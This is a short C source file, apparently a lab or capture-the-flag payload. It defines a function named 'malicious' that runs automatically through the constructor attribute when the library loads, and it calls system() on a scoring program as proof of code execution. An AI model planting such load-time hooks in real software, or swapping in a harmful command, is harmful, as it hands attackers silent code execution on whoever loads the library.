#include<stdio.h>
#include<stdlib.h>

static void malicious() __attribute__((constructor));

void malicious() {
  system("/usr/local/bin/score 043181b5-1d05-4e81-b427-04e749275262");
}
